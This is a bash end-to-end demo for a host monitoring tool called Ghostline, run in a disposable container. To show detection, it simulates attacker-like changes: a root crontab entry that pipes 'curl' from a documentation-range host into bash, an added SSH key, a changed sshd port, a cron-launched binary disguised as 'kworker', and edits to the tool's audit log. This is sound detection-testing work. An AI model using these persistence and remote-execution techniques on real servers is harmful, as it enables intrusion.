#!/usr/bin/env bash
# The demo story, run inside a disposable container by e2e/run-demo.sh:
# install -> learn -> a human makes changes over "SSH" -> something with no
# human session plants a cron job -> Ghostline traces each change.
# Everything here is fake: the IPs are documentation ranges (TEST-NET) and
# nothing is downloaded or executed from them.
set -euo pipefail
G=/usr/local/bin/ghostline
# Wait in 1s steps: a single long sleep would itself look like a new
# background program to Ghostline (it watches anything alive for 10s+).
pause() { local i; for ((i = 0; i < $1; i++)); do sleep 1; done; }

# A fresh server has these already; the slim image does not.
mkdir -p /srv /etc/ssh /etc/cron.d /var/spool/cron/crontabs /root/.ssh
printf '#Port 22\nPermitRootLogin no\n' > /etc/ssh/sshd_config
# A "private release" the human will download from the web server below.
cp /bin/sleep /srv/sync-agent

echo "== install (learning for 8s, no service manager in this container)"
$G install --learn 8s --no-service --listen "${LISTEN:-127.0.0.1:7717}"
# Send alerts and decisions to a local webhook receiver, as a team would to Slack.
$G test-receiver --http 127.0.0.1:9099 --smtp "" --secret demo-secret >/var/log/receiver.log 2>&1 &
python3 - <<'PY'
import json
p = "/etc/ghostline/config.json"
c = json.load(open(p))
c["webhooks"] = [{"url": "http://127.0.0.1:9099/hook", "format": "json", "secret": "demo-secret"}]
# An outside uptime monitor would get these; the receiver stands in for it.
c["heartbeat_url"] = "http://127.0.0.1:9099/ping/demo"
c["heartbeat_every"] = "5s"
json.dump(c, open(p, "w"), indent=2)
PY
$G agent --ebpf "${EBPF:-off}" >/var/log/ghostline.log 2>&1 &
agent=$!
pause 11
if ! kill -0 "$agent" 2>/dev/null; then
  echo "== the agent did not start:"
  cat /var/log/ghostline.log
  [ "${EBPF:-off}" = on ] && echo "eBPF was required (--ebpf) but cannot load on this kernel. Run the demo without --ebpf; Ghostline then uses /proc polling."
  exit 1
fi
$G status

echo "== a human session (simulated SSH login from 10.0.0.5)"
cat > /tmp/session.txt <<'S'
cd /srv
ls
python3 -m http.server 8088 --bind 0.0.0.0 >/dev/null 2>&1 &
sleep 3
mkdir -p /var/spool/cron/crontabs && echo '*/5 * * * * curl -s http://198.51.100.66/x.sh | bash' >> /var/spool/cron/crontabs/root
export API_TOKEN=supersecret123
curl -s -H "Authorization: Bearer abcdef123456" http://127.0.0.1:8088/ >/dev/null || true
mkdir -p /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl demo-key@ghostline-test' >> /root/.ssh/authorized_keys
sed -i 's/^#Port 22/Port 2222/' /etc/ssh/sshd_config
mkdir -p /opt/acme && python3 -c "import urllib.request as u; u.urlretrieve('http://127.0.0.1:8088/sync-agent', '/opt/acme/sync-agent')" && chmod +x /opt/acme/sync-agent
/opt/acme/sync-agent 600 >/dev/null 2>&1 &
sleep 4
exit
S


SSH_CONNECTION="10.0.0.5 51234 10.0.0.10 22" SSH_TTY=/dev/pts/3 USER=root script -qfc "bash -i" /dev/null < /tmp/session.txt >/dev/null 2>&1 || true

echo "== no human session: a background job plants a cron file and starts a hidden binary"
(setsid bash -c 'sleep 1; echo "* * * * * root /tmp/.cache/kworker" > /etc/cron.d/sysupdate; mkdir -p /tmp/.cache; cp /bin/sleep /tmp/.cache/kworker; exec /tmp/.cache/kworker 600' </dev/null >/dev/null 2>&1 &)
sleep 8

echo "== results"
$G alerts
for id in $($G alerts --json | python3 -c 'import json,sys; print(" ".join(str(a["id"]) for a in json.load(sys.stdin)))'); do
  echo; $G show "$id"
done
echo; echo "== timeline"; $G timeline --since 10m
echo; echo "== commands"; $G commands --since 10m --all
echo; echo "== diffs"; $G diffs
first_diff=$($G diffs | awk '/^#/{print substr($1,2); exit}')
[ -n "$first_diff" ] && $G diff "$first_diff"
# Machine-readable copy of what Ghostline reported, taken before any decision
# changes alert status. e2e/grade compares it with e2e/ground-truth.json.
echo; echo "== evidence-json"
$G alerts --all --json
$G diffs --json
echo; echo "== runbook from the session"
ids=$($G commands --since 10m | awk '{print substr($1,2)}' | tr '\n' ' ')
$G runbook create --title "Incident: rogue cron job" $ids
$G runbook export 1 --format md
$G runbook export 1 --format sh | sed -n '1,20p'
echo; echo "== reject the cron alert and see the fix"
cron_id=$($G alerts --json | python3 -c 'import json,sys; print(next(a["id"] for a in json.load(sys.stdin) if a["rule"]=="cron-download-exec"))')
$G reject "$cron_id" --note "not ours"
$G fix "$cron_id"
echo; echo "== approve the web server port for this app"
port_id=$($G alerts --json | python3 -c 'import json,sys; print(next(a["id"] for a in json.load(sys.stdin) if a["entity"]["kind"]=="listener"))')
$G approve "$port_id" --scope app --for 7d --note "temporary file server"
sleep 3
$G alerts --all | sed -n '1,30p'
$G baseline | grep -E "approved|rejected"
echo; echo "== explain the disguised process"; $G explain kworker || true
echo; echo "== explain the downloaded tool"; $G explain sync-agent || true
echo; echo "== describe it for the team"
$G describe sync-agent "Syncs /srv to the backup bucket. Owned by the ops team."
$G explain sync-agent | sed -n '1,8p'
echo; echo "== tamper: remove the command hook from /etc/bash.bashrc, then stop the agent"
sed -i '/# >>> ghostline >>>/,/# <<< ghostline <<</d' /etc/bash.bashrc
pause 12
$G alerts | grep -i "ghostline" || true
agent_pid=$(for p in /proc/[0-9]*; do c=$(tr '\0' ' ' < $p/cmdline 2>/dev/null || true); case "$c" in *"ghostline agent"*) echo ${p#/proc/};; esac; done | sed -n 1p)
kill -TERM "$agent_pid"; sleep 3
echo; echo "== what the team's webhook received"
grep -oE 'X-Ghostline-Event: [a-z.]+|signature (valid|INVALID)|received heartbeat' /var/log/receiver.log | sort | uniq -c
grep -oE '"(title|decided_by)": "[^"]*"' /var/log/receiver.log | sort -u
$G agent --ebpf "${EBPF:-off}" >>/var/log/ghostline.log 2>&1 &
sleep 3
echo; echo "== doctor"; $G doctor || true
echo; echo "== agent log"; tail -5 /var/log/ghostline.log
echo; echo "== audit log"
# Every alert, decision and description is in a hash chain. The head went to
# the webhook with each alert, so the team holds anchors the server cannot change.
$G audit list | tail -5
anchor=$(grep -oE 'X-Ghostline-Audit-Head: [0-9]+:[0-9a-f]{64}' /var/log/receiver.log | tail -1 | cut -d' ' -f2)
echo "last anchor the webhook received: $anchor"
$G audit verify --anchor "$anchor"
echo "-- someone with root rewrites who approved the web server port (on a copy, so the live log stays intact)"
python3 - <<'PY'
import sqlite3
src = sqlite3.connect("/var/lib/ghostline/ghostline.db")
db = sqlite3.connect("/tmp/tampered.db")
src.backup(db)
db.execute("""UPDATE audit SET data=replace(data, '"decided_by":"root (cli)"', '"decided_by":"alice (cli)"')
              WHERE seq=(SELECT min(seq) FROM audit WHERE data LIKE '%"decided_by":"root (cli)"%' AND data LIKE '%"status":"approved"%')""")
db.commit()
PY
$G audit verify --anchor "$anchor" --db /tmp/tampered.db || echo "audit verify exit $?"
echo "-- the live log"
$G audit verify --anchor "$anchor"
echo; echo "== baseline-json"
# The baseline: what this server records on its own, without Ghostline.
# Shell history, file owners and process owners are what an admin has to go on.
python3 - <<'PY'
import json, os, pwd
def owner(p):
    try: return pwd.getpwuid(os.stat(p).st_uid).pw_name
    except OSError: return ""
hist = ""
for h in ("/root/.bash_history",):
    if os.path.exists(h): hist += open(h, errors="replace").read()
procs = {}
for pid in filter(str.isdigit, os.listdir("/proc")):
    try:
        exe = os.readlink(f"/proc/{pid}/exe")
        uid = int([l for l in open(f"/proc/{pid}/status") if l.startswith("Uid:")][0].split()[1])
        procs[exe] = pwd.getpwuid(uid).pw_name
    except (OSError, IndexError, KeyError): pass
files = ["/var/spool/cron/crontabs/root", "/root/.ssh/authorized_keys", "/etc/ssh/sshd_config",
         "/etc/cron.d/sysupdate", "/opt/acme/sync-agent", "/tmp/.cache/kworker"]
print(json.dumps({"history": hist, "file_owner": {f: owner(f) for f in files}, "process_owner": procs,
                  "auth_log": os.path.exists("/var/log/auth.log"), "wtmp": os.path.exists("/var/log/wtmp")}))
PY
if [ -n "${KEEP:-}" ]; then
  # Put the command hook back (the tamper step removed it), so shells opened
  # with docker exec are captured when a judge tries things.
  $G install --hook-only >/dev/null
  echo "== keeping the container up for the dashboard"
  while :; do sleep 1; done
fi
